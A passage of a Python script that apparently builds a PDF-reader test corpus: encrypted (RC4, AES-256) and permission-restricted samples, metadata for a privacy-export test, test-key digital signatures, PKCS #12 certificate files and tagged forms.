    owner_key = hashlib.md5(pad_password(owner_password)).digest()[:5]
    o_value = rc4(owner_key, pad_password(user_password))
    key = hashlib.md5(
        pad_password(user_password) + o_value + permissions.to_bytes(4, "little", signed=True) + ident
    ).digest()[:5]
    u_value = rc4(key, PASSWORD_PADDING)

    doc = Document(name)
    doc.reserve_pages(1)
    content_num = doc.pdf.reserve()
    object_key = hashlib.md5(key + content_num.to_bytes(3, "little") + (0).to_bytes(2, "little")).digest()[:10]
    plain = text_ops([(72, 720, 24, "Encrypted sample (user password: user)")])
    doc.pdf.set(content_num, Pdf.stream("", rc4(object_key, plain)))
    doc.pdf.set(
        doc.page_nums[0],
        f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
        f" /Resources << /Font << /F1 {doc.font} 0 R >> >> /Contents {content_num} 0 R >>",
    )
    encrypt = doc.pdf.add(
        f"<< /Filter /Standard /V 1 /R 2 /Length 40 /O {hex_string(o_value)}"
        f" /U {hex_string(u_value)} /P {permissions} >>"
    )
    return doc.build(encrypt=encrypt)


class DeterministicBytes:
    """A reproducible byte stream for keys, salts and IVs (SHAKE-256 of a seed): never random."""

    def __init__(self, seed: bytes) -> None:
        self._seed = seed
        self._count = 0

    def take(self, n: int) -> bytes:
        self._count += 1
        return hashlib.shake_256(self._seed + self._count.to_bytes(4, "big")).digest(n)


# AES (FIPS-197), encryption only: enough for the AES-256 security handler (revision 6,
# ISO 32000-2, 7.6.4). Table-driven on 32-bit words; checked against FIPS-197 in main().


def _aes_tables() -> tuple[list[int], list[int], list[int], list[int], list[int]]:
    def xtime(a: int) -> int:
        return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else a << 1

    sbox = [0] * 256
    p = q = 1
    while True:
        p ^= xtime(p)  # p * 3
        q ^= q << 1  # q / 3
        q ^= q << 2
        q ^= q << 4
        q &= 0xFF
        if q & 0x80:
            q ^= 0x09
        affine = q ^ (q << 1 | q >> 7) ^ (q << 2 | q >> 6) ^ (q << 3 | q >> 5) ^ (q << 4 | q >> 4)
        sbox[p] = (affine ^ 0x63) & 0xFF
        if p == 1:
            break
    sbox[0] = 0x63
    t0 = [(xtime(s) << 24) | (s << 16) | (s << 8) | (xtime(s) ^ s) for s in sbox]

    def ror(word: int, bits: int) -> int:
        return ((word >> bits) | (word << (32 - bits))) & 0xFFFFFFFF

    return sbox, t0, [ror(w, 8) for w in t0], [ror(w, 16) for w in t0], [ror(w, 24) for w in t0]


AES_SBOX, AES_T0, AES_T1, AES_T2, AES_T3 = _aes_tables()


def _aes_key_schedule(key: bytes) -> tuple[list[int], int]:
    nk = len(key) // 4
    rounds = nk + 6
    sbox = AES_SBOX
    words = [int.from_bytes(key[4 * i:4 * i + 4], "big") for i in range(nk)]
    rcon = 1
    for i in range(nk, 4 * (rounds + 1)):
        temp = words[i - 1]
        if i % nk == 0:
            temp = ((temp << 8) | (temp >> 24)) & 0xFFFFFFFF
            temp = (sbox[temp >> 24] << 24 | sbox[temp >> 16 & 255] << 16
                    | sbox[temp >> 8 & 255] << 8 | sbox[temp & 255]) ^ (rcon << 24)
            rcon = ((rcon << 1) ^ 0x11B) if rcon & 0x80 else rcon << 1
        elif nk > 6 and i % nk == 4:
            temp = (sbox[temp >> 24] << 24 | sbox[temp >> 16 & 255] << 16
                    | sbox[temp >> 8 & 255] << 8 | sbox[temp & 255])
        words.append(words[i - nk] ^ temp)
    return words, rounds


def aes_cbc_encrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    """AES-128/256 in CBC mode without padding; `data` must be a multiple of 16 bytes."""
    if len(data) % 16:
        raise ValueError("AES-CBC input must be a multiple of 16 bytes")
    rk, rounds = _aes_key_schedule(key)
    t0, t1, t2, t3, sbox = AES_T0, AES_T1, AES_T2, AES_T3, AES_SBOX
    c0, c1, c2, c3 = (int.from_bytes(iv[i:i + 4], "big") for i in range(0, 16, 4))
    out = bytearray()
    for offset in range(0, len(data), 16):
        block = data[offset:offset + 16]
        s0 = int.from_bytes(block[0:4], "big") ^ c0 ^ rk[0]
        s1 = int.from_bytes(block[4:8], "big") ^ c1 ^ rk[1]
        s2 = int.from_bytes(block[8:12], "big") ^ c2 ^ rk[2]
        s3 = int.from_bytes(block[12:16], "big") ^ c3 ^ rk[3]
        for r in range(4, 4 * rounds, 4):
            s0, s1, s2, s3 = (
                t0[s0 >> 24] ^ t1[s1 >> 16 & 255] ^ t2[s2 >> 8 & 255] ^ t3[s3 & 255] ^ rk[r],
                t0[s1 >> 24] ^ t1[s2 >> 16 & 255] ^ t2[s3 >> 8 & 255] ^ t3[s0 & 255] ^ rk[r + 1],
                t0[s2 >> 24] ^ t1[s3 >> 16 & 255] ^ t2[s0 >> 8 & 255] ^ t3[s1 & 255] ^ rk[r + 2],
                t0[s3 >> 24] ^ t1[s0 >> 16 & 255] ^ t2[s1 >> 8 & 255] ^ t3[s2 & 255] ^ rk[r + 3],
            )
        r = 4 * rounds
        c0 = (sbox[s0 >> 24] << 24 | sbox[s1 >> 16 & 255] << 16 | sbox[s2 >> 8 & 255] << 8 | sbox[s3 & 255]) ^ rk[r]
        c1 = (sbox[s1 >> 24] << 24 | sbox[s2 >> 16 & 255] << 16 | sbox[s3 >> 8 & 255] << 8 | sbox[s0 & 255]) ^ rk[r + 1]
        c2 = (sbox[s2 >> 24] << 24 | sbox[s3 >> 16 & 255] << 16 | sbox[s0 >> 8 & 255] << 8 | sbox[s1 & 255]) ^ rk[r + 2]
        c3 = (sbox[s3 >> 24] << 24 | sbox[s0 >> 16 & 255] << 16 | sbox[s1 >> 8 & 255] << 8 | sbox[s2 & 255]) ^ rk[r + 3]
        out += c0.to_bytes(4, "big") + c1.to_bytes(4, "big") + c2.to_bytes(4, "big") + c3.to_bytes(4, "big")
    return bytes(out)


def check_aes() -> None:
    """FIPS-197 appendix C: AES-128 and AES-256 of the same block."""
    block = bytes.fromhex("00112233445566778899aabbccddeeff")
    for key, expected in [
        (bytes(range(16)), "69c4e0d86a7b0430d8cdb78070b4c55a"),
        (bytes(range(32)), "8ea2b7ca516745bfeafc49904b496089"),
    ]:
        if aes_cbc_encrypt(key, bytes(16), block).hex() != expected:
            raise AssertionError(f"AES-{len(key) * 8} does not match FIPS-197")


def pkcs7_pad(data: bytes) -> bytes:
    pad = 16 - len(data) % 16
    return data + bytes([pad]) * pad


def r6_hash(password: bytes, salt: bytes, udata: bytes) -> bytes:
    """Algorithm 2.B of ISO 32000-2 (the hash of the AES-256 security handler, revision 6)."""
    k = hashlib.sha256(password + salt + udata).digest()
    rounds = 0
    e = b""
    while rounds < 64 or e[-1] > rounds - 32:
        e = aes_cbc_encrypt(k[:16], k[16:32], (password + k + udata) * 64)
        # The first 16 bytes of E as a big-endian number, modulo 3: 256 = 1 (mod 3), so their sum.
        k = (hashlib.sha256, hashlib.sha384, hashlib.sha512)[sum(e[:16]) % 3](e).digest()
        rounds += 1
    return k[:32]


AES_TEXT = "Encrypted sample, AES-256 (user password: user)"
NO_COPY_TEXT = "Restricted sample: no copying, no printing (owner password: owner)"
NO_MODIFY_TEXT = "Restricted sample: no changes (owner password: owner)"
LOW_RES_TEXT = "Restricted sample: low-resolution printing only (owner password: owner)"
OPEN_PASSWORD_TEXT = "Restricted sample with an open password (user: user, owner: owner)"

# Permission bits of /P (ISO 32000-2, table 22), 1-based bit n is 1 << (n - 1).
PERM_PRINT = 1 << 2
PERM_MODIFY = 1 << 3
PERM_COPY = 1 << 4
PERM_ACCESSIBILITY = 1 << 9
PERM_PRINT_HQ = 1 << 11
ALL_PERMISSIONS = -4


def aes256_document(name: str, user_password: bytes, owner_password: bytes, permissions: int, text: str) -> bytes:
    """One page of `text`, encrypted with the AES-256 security handler (revision 6)."""
    stream = DeterministicBytes(f"Pdf-reader corpus {name}".encode("ascii"))
    file_key = stream.take(32)
    user_validation, user_key_salt = stream.take(8), stream.take(8)
    owner_validation, owner_key_salt = stream.take(8), stream.take(8)
    # Algorithms 8, 9 and 10 of ISO 32000-2, 7.6.4.4.
    u_value = r6_hash(user_password, user_validation, b"") + user_validation + user_key_salt
    ue_value = aes_cbc_encrypt(r6_hash(user_password, user_key_salt, b""), bytes(16), file_key)
    o_value = r6_hash(owner_password, owner_validation, u_value) + owner_validation + owner_key_salt
    oe_value = aes_cbc_encrypt(r6_hash(owner_password, owner_key_salt, u_value), bytes(16), file_key)
    perms_block = permissions.to_bytes(4, "little", signed=True) + b"\xff" * 4 + b"Tadb" + stream.take(4)
    perms_value = aes_cbc_encrypt(file_key, bytes(16), perms_block)

    doc = Document(name)
    doc.reserve_pages(1)
    iv = stream.take(16)
    plain = text_ops([(72, 720, 20, text)])
    content = doc.pdf.add(Pdf.stream("", iv + aes_cbc_encrypt(file_key, iv, pkcs7_pad(plain))))
    doc.pdf.set(
        doc.page_nums[0],
        f"<< /Type /Page /Parent {doc.pages_root} 0 R /MediaBox [0 0 612 792]"
        f" /Resources << /Font << /F1 {doc.font} 0 R >> >> /Contents {content} 0 R >>",
    )
    encrypt = doc.pdf.add(
        "<< /Filter /Standard /V 5 /R 6 /Length 256"
        " /CF << /StdCF << /Type /CryptFilter /CFM /AESV3 /AuthEvent /DocOpen /Length 32 >> >>"
        " /StmF /StdCF /StrF /StdCF"
        f" /O {hex_string(o_value)} /U {hex_string(u_value)}"
        f" /OE {hex_string(oe_value)} /UE {hex_string(ue_value)}"
        f" /P {permissions} /Perms {hex_string(perms_value)} /EncryptMetadata true >>"
    )
    return doc.build(encrypt=encrypt)


def benign_encrypted_aes256() -> bytes:
    return aes256_document("encrypted-aes256", b"user", b"owner", ALL_PERMISSIONS, AES_TEXT)


def benign_restricted_no_copy() -> bytes:
    """No open password, but the author forbids copying and printing (MVP-19)."""
    permissions = ALL_PERMISSIONS & ~PERM_COPY & ~PERM_PRINT & ~PERM_PRINT_HQ
    return aes256_document("restricted-no-copy-no-print", b"", b"owner", permissions, NO_COPY_TEXT)


def benign_restricted_no_modify() -> bytes:
    """No open password; the author forbids changing the document, so redaction is off (B2-22)."""
    permissions = ALL_PERMISSIONS & ~PERM_MODIFY
    return aes256_document("restricted-no-modify", b"", b"owner", permissions, NO_MODIFY_TEXT)


def benign_restricted_low_res_print() -> bytes:
    """No open password; printing is allowed, but not at high quality (MVP-19)."""
    permissions = ALL_PERMISSIONS & ~PERM_PRINT_HQ
    return aes256_document("restricted-low-res-print", b"", b"owner", permissions, LOW_RES_TEXT)


# The privacy export (B2-03) removes all of these; the name and tool below must not survive it.
PRIVATE_AUTHOR = "Jane Q. Private-Author"
PRIVATE_TOOL = "SecretWriter 9.1 on Windows 10.0.19045"
METADATA_TEXT = "Metadata sample: the privacy export removes every kind in this file"


def xmp_packet(author: str, tool: str) -> bytes:
    """An XMP packet naming the author and tool, with a modification date and a GPS position."""
    return (
        '<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>\n'
        '<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
        '<rdf:Description rdf:about="" xmlns:dc="http://purl.org/dc/elements/1.1/"'
        ' xmlns:xmp="http://ns.adobe.com/xap/1.0/" xmlns:exif="http://ns.adobe.com/exif/1.0/">'
        f"<dc:creator><rdf:Seq><rdf:li>{author}</rdf:li></rdf:Seq></dc:creator>"
        f"<xmp:CreatorTool>{tool}</xmp:CreatorTool><xmp:ModifyDate>2026-01-02T03:04:05Z</xmp:ModifyDate>"
        "<exif:GPSLatitude>25,2.0N</exif:GPSLatitude><exif:GPSLongitude>121,33.0E</exif:GPSLongitude>"
        "</rdf:Description></rdf:RDF></x:xmpmeta>\n"
        '<?xpacket end="w"?>'
    ).encode("utf-8")


def benign_metadata_full() -> bytes:
    """Every kind of metadata the privacy export removes (B2-03), each naming the same author."""
    doc = Document("metadata-full")
    doc.reserve_pages(1)
    def xmp() -> int:
        return doc.pdf.add_stream("/Type /Metadata /Subtype /XML", xmp_packet(PRIVATE_AUTHOR, PRIVATE_TOOL))

    catalog_xmp, page_xmp, image_xmp = xmp(), xmp(), xmp()
    piece_info = doc.pdf.add(
        f"<< /SecretWriter << /LastModified (D:20260102030405Z) /Private {pdf_string(PRIVATE_AUTHOR)} >> >>"
    )
    thumbnail = doc.pdf.add_stream(
        "/Width 2 /Height 2 /ColorSpace /DeviceGray /BitsPerComponent 8", bytes([0, 255, 255, 0])
    )
    image = doc.pdf.add_stream(
        "/Type /XObject /Subtype /Image /Width 2 /Height 2 /ColorSpace /DeviceGray /BitsPerComponent 8"
        f" /Metadata {image_xmp} 0 R",
        bytes([0, 128, 128, 0]),
    )
    note = doc.pdf.add(
        "<< /Type /Annot /Subtype /Text /Rect [72 600 92 620] /Contents (A sticky note)"
        f" /T {pdf_string(PRIVATE_AUTHOR)} /M (D:20260102030405Z) /CreationDate (D:20260101000000Z) >>"
    )
    doc.set_page(0, Page(
        lines=[(72, 720, 16, METADATA_TEXT)],
        annots=[note],
        resources=f"/XObject << /Im1 {image} 0 R >> ",
        extra_content=b"\nq 40 0 0 40 72 640 cm /Im1 Do Q\n",
        extra=f" /Metadata {page_xmp} 0 R /PieceInfo {piece_info} 0 R /Thumb {thumbnail} 0 R"
        " /LastModified (D:20260102030405Z)",
    ))
    doc.catalog_extra = f" /Metadata {catalog_xmp} 0 R /PieceInfo {piece_info} 0 R"
    info = doc.pdf.add(
        f"<< /Author {pdf_string(PRIVATE_AUTHOR)} /Title (Private title) /Subject (Private subject)"
        f" /Keywords (private, keywords) /Creator {pdf_string(PRIVATE_TOOL)} /Producer {pdf_string(PRIVATE_TOOL)}"
        " /CreationDate (D:20260101000000Z) /ModDate (D:20260102030405Z) >>"
    )
    return doc.build(info=info)


def benign_restricted_open_password() -> bytes:
    """An open password, and the author forbids copying and printing; the owner password lifts that (#88)."""
    permissions = ALL_PERMISSIONS & ~PERM_COPY & ~PERM_PRINT & ~PERM_PRINT_HQ
    return aes256_document("restricted-open-password", b"user", b"owner", permissions, OPEN_PASSWORD_TEXT)


# Digital signatures: a detached CMS (PKCS #7) signature, SHA-256 with RSA-2048, from a
# self-signed test certificate. The key is derived from a fixed seed each time the corpus is
# generated, so no key material is stored anywhere; anyone can re-derive it, so never trust it.

SIGNER_NAME = "PDF Reader test corpus signer (NOT TRUSTED)"
SIGNER_ORGANIZATION = "Pdf-reader test corpus"
SIGNER_SERIAL = 0x51A7E
OID_RSA = "1.2.840.113549.1.1.1"
OID_SHA256_RSA = "1.2.840.113549.1.1.11"
OID_SHA256 = "2.16.840.1.101.3.4.2.1"
OID_DATA = "1.2.840.113549.1.7.1"
OID_SIGNED_DATA = "1.2.840.113549.1.7.2"
OID_CONTENT_TYPE = "1.2.840.113549.1.9.3"
OID_MESSAGE_DIGEST = "1.2.840.113549.1.9.4"
SHA256_DIGEST_INFO = bytes.fromhex("3031300d060960864801650304020105000420")


def der(tag: int, content: bytes) -> bytes:
    size = len(content)
    if size < 0x80:
        length = bytes([size])
    else:
        encoded = size.to_bytes((size.bit_length() + 7) // 8, "big")
        length = bytes([0x80 | len(encoded)]) + encoded
    return bytes([tag]) + length + content


def der_seq(*items: bytes) -> bytes:
    return der(0x30, b"".join(items))


def der_set(*items: bytes) -> bytes:
    return der(0x31, b"".join(sorted(items)))


def der_int(value: int) -> bytes:
    return der(0x02, value.to_bytes(value.bit_length() // 8 + 1, "big"))


def der_oid(dotted: str) -> bytes:
    parts = [int(part) for part in dotted.split(".")]
    body = bytearray([40 * parts[0] + parts[1]])
    for value in parts[2:]:
        chunk = [value & 0x7F]
        value >>= 7
        while value:
            chunk.append(0x80 | (value & 0x7F))
            value >>= 7
        body += bytes(reversed(chunk))
    return der(0x06, bytes(body))


def der_algorithm(oid: str) -> bytes:
    return der_seq(der_oid(oid), der(0x05, b""))


SMALL_PRIMES = [n for n in range(3, 2000, 2) if all(n % d for d in range(3, int(n ** 0.5) + 1, 2))]


def is_probable_prime(n: int) -> bool:
    """Trial division, then Miller-Rabin with fixed bases (so the result is reproducible)."""
    for p in SMALL_PRIMES:
        if n % p == 0:
            return n == p
    d, s = n - 1, 0
    while d % 2 == 0:
        d //= 2
        s += 1
    for a in SMALL_PRIMES[:40]:
        x = pow(a, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(s - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True


_SIGNING_KEY: tuple[int, int, int] | None = None
_SIGNING_PRIMES: tuple[int, int] | None = None


def test_signing_key() -> tuple[int, int, int]:
    """(n, e, d) of the corpus's RSA-2048 test key, derived from a fixed seed."""
    global _SIGNING_KEY, _SIGNING_PRIMES
    if _SIGNING_KEY is None:
        stream = DeterministicBytes(b"Pdf-reader corpus test signing key (never trust it)")
        e = 65537
        primes = []
        while len(primes) < 2:
            # The top two bits set make the modulus exactly 2048 bits.
            candidate = int.from_bytes(stream.take(128), "big") | (3 << 1022) | 1
            if (candidate - 1) % e and is_probable_prime(candidate):
                primes.append(candidate)
        p, q = primes
        phi = (p - 1) * (q - 1)
        _SIGNING_KEY = (p * q, e, pow(e, -1, phi))
        _SIGNING_PRIMES = (p, q)
    return _SIGNING_KEY


def test_private_key_info() -> bytes:
    """The test key as a PKCS #8 PrivateKeyInfo (RFC 5208) over an RSAPrivateKey (RFC 8017)."""
    n, e, d = test_signing_key()
    assert _SIGNING_PRIMES is not None
    p, q = _SIGNING_PRIMES
    rsa_key = der_seq(*(der_int(value) for value in (0, n, e, d, p, q, d % (p - 1), d % (q - 1), pow(q, -1, p))))
    return der_seq(der_int(0), der_algorithm(OID_RSA), der(0x04, rsa_key))


def rsa_sign(key: tuple[int, int, int], message: bytes) -> bytes:
    """RSASSA-PKCS1-v1_5 with SHA-256."""
    n, e, d = key
    size = (n.bit_length() + 7) // 8
    digest_info = SHA256_DIGEST_INFO + hashlib.sha256(message).digest()
    encoded = b"\x00\x01" + b"\xff" * (size - len(digest_info) - 3) + b"\x00" + digest_info
    signature = pow(int.from_bytes(encoded, "big"), d, n)
    if pow(signature, e, n) != int.from_bytes(encoded, "big"):
        raise AssertionError("RSA signature does not verify")
    return signature.to_bytes(size, "big")


def test_certificate(key: tuple[int, int, int]) -> tuple[bytes, bytes]:
    """A self-signed X.509 v3 certificate for the test key, and its subject (= issuer) name."""
    # keyUsage: digitalSignature and nonRepudiation.
    return self_signed_certificate(key, SIGNER_SERIAL, SIGNER_NAME, b"260101000000Z", b"360101000000Z", b"\x06\xc0")


def self_signed_certificate(key: tuple[int, int, int], serial: int, common_name: str, valid_from: bytes,
                            valid_until: bytes, key_usage_bits: bytes) -> tuple[bytes, bytes]:
    """A self-signed X.509 v3 certificate for `key`, valid between the two UTCTimes, with a critical
    keyUsage of `key_usage_bits` (a BIT STRING's content), and its subject (= issuer) name."""
    n, e, _ = key

    def rdn(oid: str, value: str) -> bytes:
        return der_set(der_seq(der_oid(oid), der(0x0C, value.encode("utf-8"))))

    name = der_seq(rdn("2.5.4.10", SIGNER_ORGANIZATION), rdn("2.5.4.3", common_name))
    public_key = der_seq(der_algorithm(OID_RSA), der(0x03, b"\x00" + der_seq(der_int(n), der_int(e))))
    key_usage = der_seq(der_oid("2.5.29.15"), der(0x01, b"\xff"), der(0x04, der(0x03, key_usage_bits)))
    tbs = der_seq(
        der(0xA0, der_int(2)),
        der_int(serial),
        der_algorithm(OID_SHA256_RSA),
        name,
        der_seq(der(0x17, valid_from), der(0x17, valid_until)),
        name,
        public_key,
        der(0xA3, der_seq(key_usage)),
    )
    certificate = der_seq(tbs, der_algorithm(OID_SHA256_RSA), der(0x03, b"\x00" + rsa_sign(key, tbs)))
    return certificate, name


def cms_detached_signature(data: bytes) -> bytes:
    """A CMS SignedData (RFC 5652) over `data`, without the data itself (adbe.pkcs7.detached)."""
    key = test_signing_key()
    certificate, issuer = test_certificate(key)
    signed_attributes = der_set(
        der_seq(der_oid(OID_CONTENT_TYPE), der_set(der_oid(OID_DATA))),
        der_seq(der_oid(OID_MESSAGE_DIGEST), der_set(der(0x04, hashlib.sha256(data).digest()))),
    )
    signer_info = der_seq(
        der_int(1),
        der_seq(issuer, der_int(SIGNER_SERIAL)),
        der_algorithm(OID_SHA256),
        b"\xa0" + signed_attributes[1:],  # the same SET, as [0] IMPLICIT
        der_algorithm(OID_RSA),
        der(0x04, rsa_sign(key, signed_attributes)),
    )
    signed_data = der_seq(
        der_int(1),
        der_set(der_algorithm(OID_SHA256)),
        der_seq(der_oid(OID_DATA)),
        der(0xA0, certificate),
        der_set(signer_info),
    )
    return der_seq(der_oid(OID_SIGNED_DATA), der(0xA0, signed_data))


SIGNATURE_HEX_DIGITS = 8192
BYTE_RANGE_PLACEHOLDER = "[0 0000000000 0000000000 0000000000]"


def signed_sample(name: str, text: str, certify: bool) -> bytes:
    """One page with an invisible signature field; `certify` adds DocMDP P=1 (no changes)."""
    doc = Document(name)
    doc.reserve_pages(1)
    field = doc.pdf.reserve()
    signature = doc.pdf.reserve()
    reference = ""
    if certify:
        reference = (" /Reference [<< /Type /SigRef /TransformMethod /DocMDP"
                     " /TransformParams << /Type /TransformParams /P 1 /V /1.2 >> >>]")
        doc.catalog_extra += f" /Perms << /DocMDP {signature} 0 R >>"
    doc.pdf.set(
        signature,
        "<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached"
        f" /Name {pdf_string(SIGNER_NAME)} /Reason (Test corpus sample; the certificate is not trusted)"
        f" /M (D:20260101000000Z){reference}"
        f" /ByteRange {BYTE_RANGE_PLACEHOLDER} /Contents <{'0' * SIGNATURE_HEX_DIGITS}> >>",
    )
    doc.pdf.set(
        field,
        f"<< /Type /Annot /Subtype /Widget /FT /Sig /T (Signature1) /V {signature} 0 R"
        f" /Rect [0 0 0 0] /F 132 /P {doc.page_nums[0]} 0 R >>",
    )
    doc.catalog_extra += f" /AcroForm << /Fields [{field} 0 R] /SigFlags 3 >>"
    doc.set_page(0, Page(lines=[(72, 720, 20, text)], annots=[field]))
    data = bytearray(doc.build())

    # /ByteRange covers everything but the /Contents hex string, which then receives the CMS.
    start = data.index(b"<" + b"0" * SIGNATURE_HEX_DIGITS + b">")
    end = start + SIGNATURE_HEX_DIGITS + 2
    byte_range = f"[0 {start} {end} {len(data) - end}]".ljust(len(BYTE_RANGE_PLACEHOLDER)).encode("ascii")
    at = data.index(BYTE_RANGE_PLACEHOLDER.encode("ascii"))
    data[at:at + len(byte_range)] = byte_range
    cms = cms_detached_signature(bytes(data[:start] + data[end:])).hex().upper()
    if len(cms) > SIGNATURE_HEX_DIGITS:
        raise AssertionError("the CMS signature does not fit in /Contents")
    data[start + 1:end - 1] = cms.ljust(SIGNATURE_HEX_DIGITS, "0").encode("ascii")
    return bytes(data)


SIGNED_TEXT = "Signed sample (test certificate: never trust it)"


# --------------------------------------------------------------------------- certificates (B3-06)
# PKCS #12 files (RFC 7292) of the corpus's test key, for signing documents (ADR 0020): the key
# encrypted with PBES2 (PBKDF2 with HMAC-SHA-256, AES-256-CBC, RFC 8018), the whole checked with
# an HMAC-SHA-256 under the PKCS #12 key derivation, as Windows 10 1709 and later import them.

# The password of every certificate file in the corpus: a test value, public like the key.
TEST_PFX_PASSWORD = "corpus-test-password"
PFX_ITERATIONS = 2048
OID_PBES2 = "1.2.840.113549.1.5.13"
OID_PBKDF2 = "1.2.840.113549.1.5.12"
OID_HMAC_SHA256 = "1.2.840.113549.2.9"
OID_AES256_CBC = "2.16.840.1.101.3.4.1.42"
OID_SHROUDED_KEY_BAG = "1.2.840.113549.1.12.10.1.2"
OID_CERT_BAG = "1.2.840.113549.1.12.10.1.3"
OID_X509_CERTIFICATE = "1.2.840.113549.1.9.22.1"
OID_LOCAL_KEY_ID = "1.2.840.113549.1.9.21"
EXPIRED_SIGNER_NAME = "PDF Reader test corpus signer, expired (NOT TRUSTED)"
ENCRYPTION_ONLY_NAME = "PDF Reader test corpus key for encryption only (NOT TRUSTED)"


def pkcs12_kdf(digest, password: str, salt: bytes, purpose: int, iterations: int, size: int) -> bytes:
    """The key derivation of RFC 7292, appendix B.2 (`purpose` 3: the key of the MAC)."""
    u, v = digest().digest_size, digest().block_size

    def fill(data: bytes) -> bytes:
        length = v * ((len(data) + v - 1) // v)
        return (data * (length // len(data) + 1))[:length] if data else b""

    diversifier = bytes([purpose]) * v
    block = fill(salt) + fill(password.encode("utf-16-be") + b"\x00\x00")
    out = b""
    while len(out) < size:
        a = digest(diversifier + block).digest()
        for _ in range(iterations - 1):
            a = digest(a).digest()
        out += a
        b = int.from_bytes((a * (v // u + 1))[:v], "big") + 1
        block = b"".join(
            ((int.from_bytes(block[j:j + v], "big") + b) % (1 << (8 * v))).to_bytes(v, "big")
            for j in range(0, len(block), v)
        )
    return out[:size]


def check_pkcs12_kdf() -> None:
    """A published vector of the RFC 7292 derivation (Bouncy Castle's, SHA-1)."""
    derived = pkcs12_kdf(hashlib.sha1, "smeg", bytes.fromhex("0A58CF64530D823F"), 1, 1, 24)
    if derived.hex().upper() != "8AAAE6297B6CB04642AB5B077851284EB7128F1A2A7FBCA3":
        raise AssertionError("the PKCS #12 key derivation does not match its test vector")


def pkcs12_file(name: str, certificate: bytes) -> bytes:
    """A PKCS #12 file of `certificate` and the test key, under TEST_PFX_PASSWORD."""
    stream = DeterministicBytes(b"Pdf-reader corpus PKCS #12 " + name.encode("ascii"))
    salt, iv, mac_salt = stream.take(16), stream.take(16), stream.take(16)
    # Ties the key to its certificate, as importers expect.
    attributes = der_set(der_seq(der_oid(OID_LOCAL_KEY_ID), der_set(der(0x04, hashlib.sha1(certificate).digest()))))
    cert_bag = der_seq(
        der_oid(OID_CERT_BAG),
        der(0xA0, der_seq(der_oid(OID_X509_CERTIFICATE), der(0xA0, der(0x04, certificate)))),
        attributes,
    )
    key = hashlib.pbkdf2_hmac("sha256", TEST_PFX_PASSWORD.encode("utf-8"), salt, PFX_ITERATIONS, 32)
    encrypted_key = aes_cbc_encrypt(key, iv, pkcs7_pad(test_private_key_info()))
    pbes2 = der_seq(der_oid(OID_PBES2), der_seq(
        der_seq(der_oid(OID_PBKDF2), der_seq(der(0x04, salt), der_int(PFX_ITERATIONS), der_algorithm(OID_HMAC_SHA256))),
        der_seq(der_oid(OID_AES256_CBC), der(0x04, iv)),
    ))
    key_bag = der_seq(der_oid(OID_SHROUDED_KEY_BAG), der(0xA0, der_seq(pbes2, der(0x04, encrypted_key))), attributes)
    authenticated_safe = der_seq(
        der_seq(der_oid(OID_DATA), der(0xA0, der(0x04, der_seq(cert_bag)))),
        der_seq(der_oid(OID_DATA), der(0xA0, der(0x04, der_seq(key_bag)))),
    )
    mac_key = pkcs12_kdf(hashlib.sha256, TEST_PFX_PASSWORD, mac_salt, 3, PFX_ITERATIONS, 32)
    mac = hmac.new(mac_key, authenticated_safe, hashlib.sha256).digest()
    mac_data = der_seq(der_seq(der_algorithm(OID_SHA256), der(0x04, mac)), der(0x04, mac_salt), der_int(PFX_ITERATIONS))
    return der_seq(der_int(3), der_seq(der_oid(OID_DATA), der(0xA0, der(0x04, authenticated_safe))), mac_data)


def certificate_signer() -> bytes:
    certificate, _ = test_certificate(test_signing_key())
    return pkcs12_file("signer", certificate)


def certificate_expired() -> bytes:
    certificate, _ = self_signed_certificate(test_signing_key(), SIGNER_SERIAL + 1, EXPIRED_SIGNER_NAME,
                                             b"200101000000Z", b"210101000000Z", b"\x06\xc0")
    return pkcs12_file("expired", certificate)


def certificate_encryption_only() -> bytes:
    # keyUsage: keyEncipherment only.
    certificate, _ = self_signed_certificate(test_signing_key(), SIGNER_SERIAL + 2, ENCRYPTION_ONLY_NAME,
                                             b"260101000000Z", b"360101000000Z", b"\x05\x20")
    return pkcs12_file("encryption-only", certificate)
CERTIFIED_TEXT = "Certified sample: no changes allowed (DocMDP P=1)"


# What a deleted page leaves behind unless it is cleaned up (#138): its part of the structure tree
# and its form fields. Each names page two, so a test can look for the bytes.
TAGGED_ALT_TEXT = "Figure alt text that only page two has"
TAGGED_PAGE_TWO_VALUE = "Field value that only page two has"
TAGGED_PAGE_ONE_VALUE = "Field value on page one"


def benign_tagged_form() -> bytes:
    """Two tagged pages, each with a filled text field; page two's figure has alt text."""
    doc = Document("tagged-form-two-pages")
    doc.reserve_pages(2)
    tree_root = doc.pdf.reserve()
    document_elem = doc.pdf.reserve()
    paragraph = doc.pdf.add(
        f"<< /Type /StructElem /S /P /P {document_elem} 0 R /Pg {doc.page_nums[0]} 0 R /K 0 >>"
    )
    figure = doc.pdf.add(
        f"<< /Type /StructElem /S /Figure /P {document_elem} 0 R /Pg {doc.page_nums[1]} 0 R /K 0"
        f" /Alt {pdf_string(TAGGED_ALT_TEXT)} >>"
    )
    doc.pdf.set(
        document_elem,
        f"<< /Type /StructElem /S /Document /P {tree_root} 0 R /K [{paragraph} 0 R {figure} 0 R] >>",
    )
    parent_tree = doc.pdf.add(f"<< /Nums [0 [{paragraph} 0 R] 1 [{figure} 0 R]] >>")
    doc.pdf.set(
        tree_root,
        f"<< /Type /StructTreeRoot /K {document_elem} 0 R /ParentTree {parent_tree} 0 R"
        " /ParentTreeNextKey 2 >>",
    )

    def field(index: int, name: str, value: str) -> int:
        appearance = doc.pdf.add_stream(
            f"/Type /XObject /Subtype /Form /BBox [0 0 228 30] /Resources << /Font << /F1 {doc.font} 0 R >> >>",
            f"/Tx BMC BT /F1 10 Tf 2 10 Td {pdf_string(value)} Tj ET EMC".encode("latin-1"),
        )
        return doc.pdf.add(
            f"<< /Type /Annot /Subtype /Widget /FT /Tx /T ({name}) /V {pdf_string(value)}"
            f" /Rect [72 600 300 630] /F 4 /P {doc.page_nums[index]} 0 R /AP << /N {appearance} 0 R >> >>"
        )

